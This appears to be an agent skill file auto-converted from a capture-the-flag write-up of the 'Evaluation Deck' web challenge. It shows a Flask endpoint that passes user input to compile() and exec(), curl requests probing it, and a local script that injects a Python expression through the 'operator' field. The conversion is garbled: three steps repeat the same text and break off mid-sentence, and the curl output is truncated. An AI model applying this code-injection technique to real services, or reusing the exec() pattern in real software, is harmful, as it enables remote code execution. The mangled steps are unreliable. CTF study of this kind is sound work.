---
id: challenge-evaluation-deck-c4b6b9
name: Evaluation Deck
description: A powerful demon has sent one of his ghost generals into our world to ruin the fun of Halloween. The ghost can only be defeated by luck. Are you lucky enough to draw the right cards to defeat him and save this Halloween? Difficulty: Easy Overall difficulty for me: Medium In this challenge, we can start a docker instance and download a file:
category: web
triggers: [evaluation deck, general, unknown, evaluation, deck]
tools: [curl, netcat, python, file, wireshark, docker]
artifacts: [.zip, .png]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-87a4b0b5928f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Evaluation Deck

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-87a4b0b5928f.json` (`TECH-B9012464AD9CD5E2`)
**Source validation:** `imported`

## When to use

- Evaluation Deck
- general
- Unknown

## Steps

### 1. Background

A powerful demon has sent one of his ghost generals into our world to ruin the fun of Halloween. The ghost can only be defeated by luck. Are you lucky enough to draw the right cards to defeat him and save this Halloween? Difficulty: Easy Overall difficulty for me: Medium In this challenge, we can start a docker instance and download a file: Documented artifact: ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Web/Evaluation-Deck] └─# unzip web_evaluation_deck.zip Archive: web_evaluation_deck.zip creating: web_evaluation_deck/ creating: web_evaluation_deck/challenge/ inflating: web_evaluation_deck/challenge/run.py creating: web_evaluation_deck/challenge/application/ creating: web_evaluation_deck/challenge/application/static/ creating: web_evaluation_deck/challenge/application/static/images/ inflating: web_evaluation_deck/challenge/application/static/images/card_back.png inflating: web_evaluation_deck/challenge/application/static/images/card15.png inflating: web_evaluation_deck/challenge/application/s

### 2. Find the flag

Home page: Looks like the routes.py is interesting for us! In the /api/get_health route, it accepts POST request: If the request is not in JSON format, returns status 400 It needs 3 parameters: current_health, attack_power, operator If the request has no the above 3 parameters, returns status 400 Then, try to take those 3 parameter values as input, and returns a code object, which is ready to be executed and which can later be executed by the exec() function Run the above code object Let's take

```python
from flask import Blueprint, render_template, request
from application.util import response

web = Blueprint('web', __name__)
api = Blueprint('api', __name__)

@web.route('/')
def index():
    return render_template('index.html')

@api.route('/get_health', methods=['POST'])
def count():
    if not request.is_json:
        return response('Invalid JSON!'), 400

    data = request.get_json()

    current_health = data.get('current_health')
    attack_power = data.get('attack_power')
    operator = data.get('operator')
    
    if not current_health or not attack_power or not operator:
        return response('All fields are required!'), 400

    result = {}
    try:
        code = compile(f'result = {int(current_health)} {operator} {int(attack_power)}', '', 'exec')
        exec(code, result)
        return response(result.get('result'))
    except:
        return response('Something Went Wrong!'), 500
```

**Expected:** ┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application] └─# curl http://{target_ip}:30611/api/get_health -X POST -H "Content-Type: application/json" -d '{"current_health":"100","attack_power":"0","operator":"-"}' {"message":100} ... ┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application] └─# curl http://{target_ip}:30611/api/get_health -X POST -H "Content-Type: application/json" -d '{"current_health":"100","attack_power":"0","operator":"test"}' {

### 3. Find the flag (command 2)

Home page: Looks like the routes.py is interesting for us! In the /api/get_health route, it accepts POST request: If the request is not in JSON format, returns status 400 It needs 3 parameters: current_health, attack_power, operator If the request has no the above 3 parameters, returns status 400 Then, try to take those 3 parameter values as input, and returns a code object, which is ready to be executed and which can later be executed by the exec() function Run the above code object Let's take

```python
web = Blueprint('web', __name__)
api = Blueprint('api', __name__)
###
###
code = compile(f'result = {int(current_health)} {operator} {int(attack_power)}', '', 'exec')
exec(code, result)
```

**Expected:** ┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application] └─# curl http://{target_ip}:30611/api/get_health -X POST -H "Content-Type: application/json" -d '{"current_health":"100","attack_power":"0","operator":"-"}' {"message":100} ... ┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application] └─# curl http://{target_ip}:30611/api/get_health -X POST -H "Content-Type: application/json" -d '{"current_health":"100","attack_power":"0","operator":"test"}' {

### 4. Find the flag (command 3)

Home page: Looks like the routes.py is interesting for us! In the /api/get_health route, it accepts POST request: If the request is not in JSON format, returns status 400 It needs 3 parameters: current_health, attack_power, operator If the request has no the above 3 parameters, returns status 400 Then, try to take those 3 parameter values as input, and returns a code object, which is ready to be executed and which can later be executed by the exec() function Run the above code object Let's take

```python
#!/usr/bin/env python3

def count():
	current_health = 0
	operator = ",print('hello'),"
	attack_power = 0

	result = {}

	code = compile(f'result = {int(current_health)} {operator} {int(attack_power)}', '', 'exec')
	exec(code, result)
	
	return result
	
if __name__ == '__main__':
	print(count())
```

**Expected:** ┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application] └─# curl http://{target_ip}:30611/api/get_health -X POST -H "Content-Type: application/json" -d '{"current_health":"100","attack_power":"0","operator":"-"}' {"message":100} ... ┌──(root🌸siunam)-[~/…/Evaluation-Deck/web_evaluation_deck/challenge/application] └─# curl http://{target_ip}:30611/api/get_health -X POST -H "Content-Type: application/json" -d '{"current_health":"100","attack_power":"0","operator":"test"}' {

## Placeholders to review

`POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
